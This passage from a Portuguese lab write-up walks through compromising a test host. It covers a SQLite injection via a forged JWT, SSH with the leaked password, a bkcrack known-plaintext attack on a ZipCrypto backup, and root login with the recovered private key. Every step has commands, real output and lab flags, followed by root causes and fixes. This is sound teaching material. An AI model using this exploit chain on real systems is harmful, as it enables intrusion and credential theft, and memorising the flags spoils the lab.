```

| Elemento / operador | O que faz | Por que usamos aqui |
|---|---|---|
| aspas duplas externas | Mantêm o payload como um argumento do shell | Permitem aspas simples literais dentro do SQL |
| `||` | Concatena strings no SQLite | Une usuário, separador e senha na coluna refletida |
| `':'` | Separador literal | Facilita distinguir os campos |
| `'x'` | Preenche a segunda coluna | Mantém três colunas |
| `id` | Preenche a terceira coluna com tipo compatível | Completa a projeção |
| `WHERE username='brian'` | Restringe a linha | Extrai somente o objetivo do laboratório |
| `-- -` | Comenta o sufixo original | Evita erro pela aspa adicionada |

O token resultante foi enviado no cookie `session` para `/portal`.

**Saída obtida:**

```html
<strong>Hey brian:Standingbytheseaside12, <br>Wanna Publish a book ?</strong>
```

**Decisão:** testar as credenciais em SSH, serviço já enumerado na porta 22.

## Fase 6 — Acessar o host como brian

### 6.1 Validar as credenciais

> ⚠️ O comando contém senha em texto puro no processo local. Em operação real, prefira prompt interativo ou agente seguro; aqui ele foi usado para preservar uma execução reproduzível no laboratório.

**Objetivo:** autenticar no SSH e coletar identidade, hostname e arquivos próximos.

```bash
sshpass -p 'Standingbytheseaside12' ssh -o StrictHostKeyChecking=accept-new brian@192.168.134.222 'id; whoami; hostname; uname -a; pwd; ls -la /home/brian; find /home/brian -maxdepth 3 -type f -printf "%M %u:%g %s %p\n" 2>/dev/null'
```

| Parâmetro / operador | O que faz | Por que usamos aqui |
|---|---|---|
| `sshpass -p` | Fornece a senha ao SSH | Valida a credencial extraída sem interação |
| aspas simples da senha | Impedem interpretação pelo shell | Preservam o texto exatamente |
| `ssh` | Abre transporte SSH | Executa comandos autenticados no alvo |
| `-o StrictHostKeyChecking=accept-new` | Aceita somente uma chave de host ainda desconhecida | Evita prompt inicial e preserva mudanças futuras |
| `brian@IP` | Usuário e host remotos | Define o contexto de execução no alvo |
| string final entre aspas | Comando transportado | É interpretada pelo shell remoto, não pelo atacante |
| `;` | Executa comandos em sequência | Coleta várias evidências na mesma conexão |
| `2>/dev/null` | Descarta erros de permissão do `find` | Mantém a lista legível |
| `-maxdepth 3` | Limita a árvore | Foca no diretório pessoal |

**Payload executado no alvo — não executar isoladamente no atacante:** `id`, `whoami`, `hostname`, `uname`, `pwd`, `ls` e `find` dentro da string final foram interpretados pelo shell remoto depois da autenticação SSH.

**Saída obtida:**

```text
uid=1000(brian) gid=1000(brian) groups=1000(brian)
brian
scarlet
Linux scarlet 5.15.0-41-generic #44-Ubuntu SMP Wed Jun 22 14:20:53 UTC 2022 x86_64 GNU/Linux
/home/brian
-rw-r--r-- 1 brian brian 33 Jul 17 16:51 local.txt
drwxr-x--- 9 brian brian 4096 Jul 17 16:55 web
-rwxr-x--- brian:brian 466 /home/brian/web/helpers/JWTHelper.js
-rwxr-x--- brian:brian 1242 /home/brian/web/helpers/DBHelper.js
```

### 6.2 Confirmar a causa-raiz no código

O `find` anterior revelou os caminhos; só então eles foram lidos por SSH.

**Objetivo:** comparar o comportamento observado com a implementação real.

```bash
sshpass -p 'Standingbytheseaside12' ssh brian@192.168.134.222 'sed -n "1,220p" /home/brian/web/helpers/JWTHelper.js; sed -n "1,240p" /home/brian/web/helpers/DBHelper.js'
```

| Parâmetro / operador | O que faz | Por que usamos aqui |
|---|---|---|
| `sed -n` | Não imprime automaticamente todas as linhas | Permite selecionar intervalo |
| `1,220p` / `1,240p` | Imprime linhas 1 até o limite | Os arquivos tinham menos linhas e foram capturados integralmente |
| `;` | Executa a segunda leitura após a primeira | Coleta ambos os componentes |
| aspas externas | Transportam o comando pelo SSH | A interpretação ocorre no alvo |

**Payload executado no alvo — não executar isoladamente no atacante:** os dois `sed` leem arquivos do host `scarlet` através do transporte SSH completo acima.

**Saída obtida:**

```javascript
return (await jwt.verify(token, publicKey, { algorithms: ['RS256', 'HS256'] }));
```

```javascript
db.get(`SELECT * FROM users WHERE username = '${username}'`, (err, data) => {
```

**O que observar:** a primeira linha permite explicitamente os dois algoritmos com a mesma variável `publicKey`; a segunda concatena diretamente o claim em SQL. Isso confirma as duas vulnerabilidades sem depender apenas de sintomas.

### 6.3 Prova de usuário

O `ls` anterior revelou `/home/brian/local.txt` antes de sua leitura.

```bash
sshpass -p 'Standingbytheseaside12' ssh brian@192.168.134.222 'ls -l /home/brian/local.txt; cat /home/brian/local.txt'
```

| Elemento | O que faz | Por que usamos aqui |
|---|---|---|
| transporte `sshpass` + `ssh` | Executa no alvo | Distingue shell local e remoto |
| `ls -l` | Verifica caminho e permissões | Satisfaz descoberta antes da leitura |
| `;` | Encadeia independentemente do resultado | Em seguida solicita o conteúdo |
| `cat` | Lê o arquivo | Obtém a prova de usuário |

**Payload executado no alvo — não executar isoladamente no atacante.**

**Saída obtida:**

```text
-rw-r--r-- 1 brian brian 33 Jul 17 16:51 /home/brian/local.txt
fa49a3a6864abcb7226a48efbac85fb6
```

## Fase 7 — Recuperar o backup e atacar ZipCrypto

### 7.1 Encontrar o ZIP

**Objetivo:** pesquisar backups e arquivos ZIP acessíveis sem adivinhar o caminho.

```bash
sshpass -p 'Standingbytheseaside12' ssh brian@192.168.134.222 'find / -type f \( -iname "*.zip" -o -iname "*backup*" \) -printf "%M %u:%g %s %p\n" 2>/dev/null'
```

| Parâmetro / operador | O que faz | Por que usamos aqui |
|---|---|---|
| `find /` | Parte da raiz do alvo | Procura em todos os caminhos alcançáveis |
| `-type f` | Mantém somente arquivos | Exclui diretórios |
| `\(` e `\)` | Agrupam condições para o `find` após escapar do shell | Faz o OR valer apenas para nomes |
| `-iname` | Compara ignorando maiúsculas | Encontra variantes de nome |
| `*.zip` | Glob passado ao `find` por estar entre aspas | Procura extensão ZIP sem expansão local |
| `-o` | OR lógico do `find` | Aceita ZIP ou nome contendo backup |
| `*backup*` | Nome contendo `backup` | Cobre arquivos sem extensão `.zip` |
| `2>/dev/null` | Descarta erros de permissão | Destaca resultados úteis |

**Payload executado no alvo — não executar isoladamente no atacante.**

**Saída obtida relevante:**

```text
-rw-r--r-- brian:brian 3557636 /opt/backup.zip
```

### 7.2 Copiar e identificar criptografia

> ⚠️ `sshpass` expõe a senha localmente durante a cópia, conforme alertado anteriormente.

**Objetivo:** trazer uma cópia para análise offline e preservar seu hash.

```bash
sshpass -p 'Standingbytheseaside12' scp brian@192.168.134.222:/opt/backup.zip /root/lab-192.168.134.222/backup.zip
sha256sum /root/lab-192.168.134.222/backup.zip
7z l -slt /root/lab-192.168.134.222/backup.zip
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `scp origem destino` | Copia via SSH | Mantém a análise pesada fora do alvo |
| `:` após o host | Separa host e caminho remoto | Indica que `/opt/backup.zip` existe no alvo |
| `sha256sum` | Calcula hash | Preserva integridade do artefato |
| `7z l` | Lista conteúdo sem extrair | Evita prompt de senha e mostra metadados |
| `-slt` | Formato técnico por campos | Revela método e flag de criptografia |

**Saída obtida:**

```text
9b6799ea4fd7a1cf7e8f8c3f251ba8fbd74cbe078f3bbf910f4dace0614b83ea  /root/lab-192.168.134.222/backup.zip

Path = ssh-keys/id_rsa
Size = 2602
Packed Size = 1988
Encrypted = +
Method = ZipCrypto Deflate

Path = web/assets/images/mbr-9.jpg
Size = 324019
Packed Size = 323673
Encrypted = +
Method = ZipCrypto Deflate
```

> Saída truncada — o ZIP contém 83 entradas e a listagem real está em `/root/lab-192.168.134.222/evidence/34-7z-list.txt`.

### 7.3 Obter o plaintext correspondente

O arquivo cifrado inclui uma cópia do site. O `find` na fase de acesso revelou `/home/brian/web`; a listagem do ZIP revelou o caminho exato `web/assets/images/mbr-9.jpg`. O mesmo ativo foi então copiado em claro do webroot.

> ⚠️ `sshpass` expõe a senha localmente durante esta cópia de laboratório.

```bash
mkdir -p /root/lab-192.168.134.222/known/web/assets/images
sshpass -p 'Standingbytheseaside12' scp brian@192.168.134.222:/home/brian/web/assets/images/mbr-9.jpg /root/lab-192.168.134.222/known/web/assets/images/mbr-9.jpg
ls -l /root/lab-192.168.134.222/known/web/assets/images/mbr-9.jpg
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `mkdir -p` | Recria a hierarquia do ZIP | O nome interno precisa ser reproduzível |
| `scp` | Copia o plaintext do alvo | Obtém o par correspondente em claro |
| `ls -l` | Mostra tamanho | Compara com o metadado da entrada cifrada |

**Saída obtida:**

```text
-rwxr-x--- 1 root root 324019 Jul 17 12:59 /root/lab-192.168.134.222/known/web/assets/images/mbr-9.jpg
```

**O que observar:** os `324019` bytes coincidem com o tamanho não comprimido registrado no backup.

### 7.4 Instalar bkcrack e preparar o plaintext comprimido

O `bkcrack` não existia localmente (`zsh: command not found: bkcrack`). O release oficial 1.8.1 para Linux x86_64 foi baixado de https://github.com/kimci86/bkcrack/releases/tag/v1.8.1 e extraído em `/root/lab-192.168.134.222/bkcrack-1.8.1-Linux-x86_64/`.

**Objetivo:** comprimir o plaintext com Info-ZIP para produzir os bytes Deflate correspondentes aos cifrados.

```bash
cd /root/lab-192.168.134.222/known
zip /root/lab-192.168.134.222/plain.zip web/assets/images/mbr-9.jpg
zipinfo -l /root/lab-192.168.134.222/plain.zip
```

| Parâmetro / operador | O que faz | Por que usamos aqui |
|---|---|---|
| `cd` | Muda o diretório local | Faz a entrada ter o mesmo caminho relativo do backup |
| `zip destino entrada` | Cria ZIP não cifrado | Gera o fluxo Deflate conhecido para o ataque |
| `zipinfo -l` | Lista em formato longo | Confirma tamanhos original e comprimido |

**Saída obtida:**

```text
adding: web/assets/images/mbr-9.jpg (deflated 0%)
-rwxr-x---  3.0 unx 324019 bx 323661 defN 26-Jul-17 12:59 web/assets/images/mbr-9.jpg
```

Os `323661` bytes comprimidos somados ao cabeçalho de criptografia de 12 bytes explicam os `323673` bytes da entrada cifrada.

### 7.5 Recuperar o estado interno ZipCrypto

**Objetivo:** correlacionar ciphertext e plaintext comprimido para recuperar as três chaves internas.

```bash
/root/lab-192.168.134.222/bkcrack-1.8.1-Linux-x86_64/bkcrack -C /root/lab-192.168.134.222/backup.zip -c web/assets/images/mbr-9.jpg -P /root/lab-192.168.134.222/plain.zip -p web/assets/images/mbr-9.jpg
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-C backup.zip` | Define o arquivo cifrado | Fonte do ciphertext ZipCrypto |
| `-c caminho` | Escolhe a entrada cifrada | Ativo cujo conteúdo em claro foi obtido |
| `-P plain.zip` | Define o ZIP com plaintext comprimido | Fornece bytes Deflate correspondentes |
| `-p caminho` | Escolhe a entrada em claro | Correlaciona o mesmo arquivo |

**Saída obtida:**

```text
bkcrack 1.8.1 - 2025-10-25
[13:00:56] Z reduction using 323654 bytes of known plaintext
[13:00:58] Attack on 49 Z values at index 304699
Keys: c45cce0e 772c014e 98bbd8be
Found a solution. Stopping.
```

**O que observar:** as três palavras hexadecimais representam o estado interno do gerador ZipCrypto. A senha original não foi recuperada nem necessária.

### 7.6 Remover a criptografia e extrair a chave root

**Objetivo:** usar o estado recuperado para criar uma cópia decifrada e extrair somente a chave necessária.

```bash
/root/lab-192.168.134.222/bkcrack-1.8.1-Linux-x86_64/bkcrack -C /root/lab-192.168.134.222/backup.zip -k c45cce0e 772c014e 98bbd8be -D /root/lab-192.168.134.222/backup-decrypted.zip
unzip -o /root/lab-192.168.134.222/backup-decrypted.zip ssh-keys/id_rsa -d /root/lab-192.168.134.222/decrypted
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-k k0 k1 k2` | Fornece as três chaves internas | Evita qualquer necessidade da senha |
| `-D arquivo` | Gera cópia sem senha | Permite usar ferramentas ZIP comuns |
| `unzip -o` | Extrai e sobrescreve cópia local existente | Execução repetível em diretório de evidência |
| `ssh-keys/id_rsa` | Seleciona uma única entrada | Minimiza exposição de dados do backup |
| `-d diretório` | Define destino local | Isola o artefato decifrado |

**Saída obtida:**

```text
[13:01:22] Writing decrypted archive /root/lab-192.168.134.222/backup-decrypted.zip
100.0 % (53 / 53)
inflating: /root/lab-192.168.134.222/decrypted/ssh-keys/id_rsa
```

### 7.7 Validar e proteger a chave local

**Objetivo:** confirmar tipo/fingerprint e aplicar a permissão exigida pelo cliente OpenSSH.

```bash
file /root/lab-192.168.134.222/decrypted/ssh-keys/id_rsa
sha256sum /root/lab-192.168.134.222/decrypted/ssh-keys/id_rsa
ssh-keygen -lf /root/lab-192.168.134.222/decrypted/ssh-keys/id_rsa
chmod 600 /root/lab-192.168.134.222/decrypted/ssh-keys/id_rsa
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `file` | Detecta o formato | Confirma uma private key OpenSSH |
| `sha256sum` | Identifica os bytes | Preserva integridade do artefato |
| `ssh-keygen -l` | Lista fingerprint | Valida que o parser SSH entende a chave |
| `-f` | Define o arquivo de chave | Aponta para o artefato extraído |
| `chmod 600` | Somente dono lê/escreve | O cliente SSH rejeita chave privada aberta a terceiros |

**Saída obtida:**

```text
/root/lab-192.168.134.222/decrypted/ssh-keys/id_rsa: OpenSSH private key
68292193ebf3849f76ff90e663817d42690869606f092e628b78a6070bea68cc  /root/lab-192.168.134.222/decrypted/ssh-keys/id_rsa
WARNING: UNPROTECTED PRIVATE KEY FILE!
Permissions 0644 for '.../id_rsa' are too open.
3072 SHA256:2MH5NGNvxX7sxoOhlYBchUXE+v38GBAim2FA3U3MU1U no comment (RSA)
```

**Por quê / Decisão:** o warning ocorreu antes do `chmod 600`; depois da correção, a chave ficou aceitável para autenticação.

## Fase 8 — Validar root e provas

O acesso SSH é permitido porque a chave privada extraída corresponde a uma chave autorizada para `root` no alvo.

**Objetivo:** autenticar com chave, comprovar `uid=0`, listar `/root` e só então ler a prova descoberta.

```bash
ssh -i /root/lab-192.168.134.222/decrypted/ssh-keys/id_rsa -o IdentitiesOnly=yes root@192.168.134.222 'id; whoami; hostname; pwd; ls -la /root; cat /root/proof.txt'
```

| Parâmetro / operador | O que faz | Por que usamos aqui |
|---|---|---|
| `ssh -i caminho` | Usa a chave privada indicada | Autentica com o artefato recuperado |
| `-o IdentitiesOnly=yes` | Não oferece outras chaves do agente | Garante que o teste valida esta chave específica |
| `root@IP` | Define usuário privilegiado e alvo | Objetivo final do laboratório |
| string entre aspas | Comandos transportados | Executados pelo shell remoto após autenticação |
| `;` | Executa cada coleta em sequência | Registra identidade, contexto, descoberta e prova |
| `ls -la /root` | Lista inclusive ocultos | Revela `proof.txt` antes de lê-lo |
| `cat /root/proof.txt` | Lê a prova já descoberta | Confirma domínio administrativo |

**Payload executado no alvo — não executar isoladamente no atacante.**

**Saída obtida:**

```text
uid=0(root) gid=0(root) groups=0(root)
root
scarlet
/root
-rw------- 1 root root 33 Jul 17 16:51 proof.txt
1495f975038c6442d8aea0ac9269bf24
```

## Troubleshooting real

### Erro de aspas ao extrair links

Uma tentativa de combinar `curl` e expressão regular falhou antes de enviar a requisição:

```text
zsh:2: unmatched '
```

**Causa:** camadas de aspas simples e duplas se fecharam de forma incompatível no comando composto. O trabalho prosseguiu usando o HTML salvo e buscas `rg` mais simples, sem depender desse one-liner.

### Comentário SQL incompatível

O payload com comentário `#` produziu `HTTP 500`, enquanto `-- -` funcionou.

```text
claim=' OR 1=1# status=500
claim=' OR 1=1-- - status=200 result=Hey brian
```

**Causa:** `#` não é o comentário de linha adequado ao SQLite neste contexto; `--` é reconhecido.

### CMake ausente

Foi tentada compilação do repositório oficial:

```bash
cmake -S . -B build -DCMAKE_BUILD_TYPE=Release
```

| Parâmetro | O que faz | Por que foi tentado |
|---|---|---|
| `-S .` | Define a árvore-fonte atual | O repositório havia sido clonado |
| `-B build` | Define diretório de build | Separa fontes e objetos |
| `-DCMAKE_BUILD_TYPE=Release` | Solicita otimização | Ataque criptanalítico se beneficia de performance |

**Saída obtida:**

```text
zsh:4: command not found: cmake
```

**Correção:** foi baixado o binário oficial pré-compilado `bkcrack-1.8.1-Linux-x86_64.tar.gz` do release v1.8.1.

### `sudo -n -l` não concedeu enumeração

```bash
sshpass -p 'Standingbytheseaside12' ssh brian@192.168.134.222 'sudo -n -l 2>&1'
```

| Elemento / operador | O que faz | Por que foi testado |
|---|---|---|
| `sudo -n` | Não solicita senha interativamente | Testa autorização sem travar a sessão |
| `-l` | Lista regras sudo | Procura vetor direto de privilégio |
| `2>&1` | Junta stderr com stdout | Preserva o erro na evidência |

**Saída obtida:**

```text
sudo: a password is required
```

**Decisão:** não houve regra sem senha demonstrada; a investigação seguiu para arquivos de backup.

## Causa-raiz e correções

| Vulnerabilidade | Causa-raiz observada | Impacto | Correção recomendada |
|---|---|---|---|
| Export NFS excessivo | `/mnt/share *` expõe `public.key` a qualquer cliente | Fornece o material usado na confusão JWT | Restringir clientes, aplicar menor privilégio e não usar NFS público para artefatos de autenticação |
| Confusão JWT HS/RSA | `jwt.verify(... publicKey, { algorithms: ['RS256','HS256'] })` | Qualquer pessoa com a chave pública forja sessão | Fixar apenas `RS256`; validar tipo de chave e algoritmo no servidor; atualizar biblioteca |
| SQLi no claim | Template literal em `SELECT * FROM users WHERE username = '${username}'` | Leitura arbitrária do SQLite após token forjado | Usar query parametrizada `WHERE username = ?`; não confiar em claims como entrada SQL |
| Senha reutilizada | Senha de `brian` no banco também autentica no SSH | Converte vazamento web em shell | Senhas únicas, hash forte no banco e autenticação SSH por chave/MFA |
| ZipCrypto | Backup usa criptografia PKWARE legada e inclui cópias de arquivos públicos | Plaintext conhecido recupera o estado e decifra `id_rsa` | Usar AES autenticado, excluir chaves privadas de backups web e separar senhas/chaves |
| Chave root reutilizável | Private key de root está no backup e aceita SSH direto | Escalada imediata para `uid=0` | Desabilitar login SSH de root, rotacionar chave, usar usuário nominal + sudo e proteger backups |

## Cadeia de exploração

```text
192.168.134.222
  → NFS /mnt/share
  → public.key RSA de 4096 bits
  → JWT HS256 assinado com a chave pública
  → /portal autenticado
  → SQLi no claim username
  → UNION de 3 colunas
  → brian:Standingbytheseaside12
  → SSH brian
  → /opt/backup.zip
  → plaintext web/assets/images/mbr-9.jpg
  → bkcrack: c45cce0e 772c014e 98bbd8be
  → ssh-keys/id_rsa decifrada
  → SSH root
  → uid=0 + proof.txt
```

## Glossário

| Termo | Explicação |
|---|---|
| AES | Cifra simétrica moderna; em modo autenticado também detecta adulteração |
| Base64url | Variante de Base64 segura para URLs, usada nas partes do JWT |
| Ciphertext | Dados cifrados |
| Claim | Campo de dados dentro do payload JWT, como `username` |
| Cookie | Par nome/valor enviado pelo navegador/cliente em requisições HTTP |
| CRC | Código de verificação de integridade usado em ZIP; não é proteção criptográfica |
| DDL | Linguagem de definição de dados; aqui, o texto `CREATE TABLE` |
| Deflate | Algoritmo de compressão usado nas entradas do ZIP |
| Express | Framework web para Node.js identificado pela aplicação |
| HMAC | Código de autenticação baseado em hash e segredo compartilhado |
| HS256 | JWT com HMAC-SHA256, algoritmo simétrico |
| HTTP | Protocolo usado pela aplicação web |
| JWT | Token JSON assinado, dividido em header, payload e assinatura |
| NFS | Network File System, compartilhamento de arquivos em rede |
| NSE | Nmap Scripting Engine, scripts de enumeração do Nmap |
| Plaintext | Dados correspondentes antes da criptografia |
| RPC | Remote Procedure Call; infraestrutura usada pelos serviços auxiliares do NFS |
| RSA | Criptografia/assinatura assimétrica com chave privada e pública |
| RS256 | JWT com assinatura RSA e SHA-256 |
| SGBD | Sistema gerenciador de banco de dados |
| SHA-256 | Função hash usada para fingerprints e em HS256/RS256 |
| SQLi | Injeção de SQL causada por entrada não parametrizada |
| SQLite | Banco de dados embutido usado pelo aplicativo |
| SSH | Protocolo seguro de acesso remoto |
| UNION | Operador SQL que combina linhas de duas consultas compatíveis |
| Virtual host | Hostname que seleciona um site específico no servidor HTTP |
| ZipCrypto | Criptografia legada do formato ZIP, vulnerável a plaintext conhecido |
| bkcrack | Ferramenta que implementa o ataque conhecido de Biham–Kocher ao ZipCrypto |
| Estado interno | Três valores de 32 bits que determinam o keystream do ZipCrypto |
| Fingerprint | Resumo criptográfico usado para identificar chave ou arquivo |
| Keystream | Fluxo pseudoaleatório combinado com o plaintext para cifrar |
| Middleware | Código executado entre a requisição e a rota, aqui responsável por validar JWT |
| Root | Conta administrativa Unix de UID 0 |
| UID | Identificador numérico de usuário em Unix/Linux |

## Checklist final

- [x] A rota local até o alvo foi comprovada antes de usar IP de atacante.
- [x] Todas as portas TCP foram enumeradas antes do scan direcionado.
- [x] O export NFS foi montado como somente leitura.
- [x] O arquivo de chave foi identificado por conteúdo e hash.
- [x] Um JWT legítimo revelou algoritmo, claim e cookie.
- [x] A confusão HS/RSA foi validada com valor benigno antes da SQLi.
- [x] A SQLi foi construída por erro, comentário, colunas, reflexão e schema.
- [x] A extração foi limitada ao usuário `brian`.
- [x] Credenciais foram validadas em SSH e a identidade remota foi registrada.
- [x] O caminho de `local.txt` foi listado antes de sua leitura.
- [x] O caminho de `backup.zip` foi descoberto por `find`.
- [x] O tipo ZipCrypto e o par plaintext/ciphertext foram comprovados por tamanho.
- [x] As chaves internas foram recuperadas sem fabricar ou adivinhar senha.
- [x] A chave privada foi validada e protegida com modo `600`.
- [x] `/root/proof.txt` foi listado antes de ser lido.
- [x] `uid=0`, `local.txt` e `proof.txt` foram comprovados.

## Limpeza

O export NFS foi montado como somente leitura. Para desmontar ao encerrar o estudo:

**Não executado nesta máquina — alternativa didática**

```bash
umount /root/lab-192.168.134.222/nfs
```

Os artefatos locais ficam em `/root/lab-192.168.134.222/` para auditoria. A conta `scarletlab` foi criada pelo fluxo normal do laboratório; nenhuma rotina de remoção foi exposta ou executada. Nenhum arquivo do alvo foi sobrescrito durante a exploração.
